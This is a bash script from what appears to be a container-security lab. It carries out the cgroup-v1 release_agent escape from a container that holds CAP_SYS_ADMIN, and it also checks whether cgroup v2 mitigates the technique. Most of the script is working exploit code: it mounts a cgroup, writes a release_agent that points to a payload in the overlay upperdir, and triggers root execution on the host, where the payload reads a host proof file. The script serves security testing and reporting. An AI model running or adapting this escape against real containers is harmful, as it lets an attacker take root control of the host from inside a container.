#!/usr/bin/env bash
# =============================================================================
#  03b' — ESCAPE with only CAP_SYS_ADMIN via the cgroup-v1 release_agent trick
#  (Pillar 2, path A'). Also demonstrates how cgroup v2 (Ubuntu 24.04 default)
#  NEUTRALISES this classic technique — a key "current" finding for the report.
#       bash escape-cap-sys-admin.sh
#  Run INSIDE dsl-capadmin (cap_add SYS_ADMIN, apparmor/seccomp unconfined). LAB ONLY.
# =============================================================================
set -uo pipefail
msg(){ printf '\033[1;31m[escape]\033[0m %s\n' "$*"; }

caphex=$(grep -i '^CapEff' /proc/self/status | awk '{print $2}')
(( 0x$caphex & (1 << 21) )) || { msg "No CAP_SYS_ADMIN — cannot mount cgroup."; exit 1; }

if [ -f /sys/fs/cgroup/cgroup.controllers ]; then
  msg "Host uses cgroup v2 (unified). The release_agent technique does NOT apply:"
  msg "  - there is no writable release_agent in v2;"
  msg "  - modern runc/containerd defaults close this path."
  msg "FINDING: a classic SYS_ADMIN escape is mitigated by the modern default."
  msg "To demonstrate the historical attack, boot the host with cgroup v1:"
  msg "  GRUB_CMDLINE_LINUX=\"systemd.unified_cgroup_hierarchy=0\"  (then re-run)."
  echo "RESULT: NOT_APPLICABLE (cgroup v2 — classic release_agent escape mitigated)"
  exit 3
fi

msg "Host exposes cgroup v1 — attempting the release_agent escape..."
set -e
mkdir -p /tmp/cgrp && mount -t cgroup -o rdma cgroup /tmp/cgrp 2>/dev/null || \
  mount -t cgroup -o memory cgroup /tmp/cgrp
mkdir -p /tmp/cgrp/x
echo 1 > /tmp/cgrp/x/notify_on_release
# host path of our writable overlay layer:
host_path=$(sed -n 's/.*\bupperdir=\([^,]*\).*/\1/p' /etc/mtab | head -1)
[ -n "$host_path" ] || { msg "could not resolve overlay upperdir"; exit 4; }
echo "$host_path/payload" > /tmp/cgrp/release_agent
cat > /payload <<EOF
#!/bin/sh
cat /root/HOST_PROOF.txt > "$host_path/escape_output" 2>&1
id >> "$host_path/escape_output" 2>&1
EOF
chmod +x /payload
# trigger: run a process in the cgroup and let it exit -> host runs release_agent as root
sh -c "echo \$\$ > /tmp/cgrp/x/cgroup.procs"
sleep 1
echo "---------------- HOST PROOF ----------------"
if [ -f /escape_output ] && grep -q "DOCKER-SEC-LAB host proof" /escape_output 2>/dev/null; then
  cat /escape_output
  echo "--------------------------------------------"
  msg "ESCAPE SUCCESS: release_agent executed on the host (read the host marker)."
  echo "RESULT: SUCCESS"
else
  [ -f /escape_output ] && cat /escape_output
  echo "--------------------------------------------"
  msg "No host marker captured — likely a timing issue or a mitigated host."
  echo "RESULT: INCONCLUSIVE"
fi
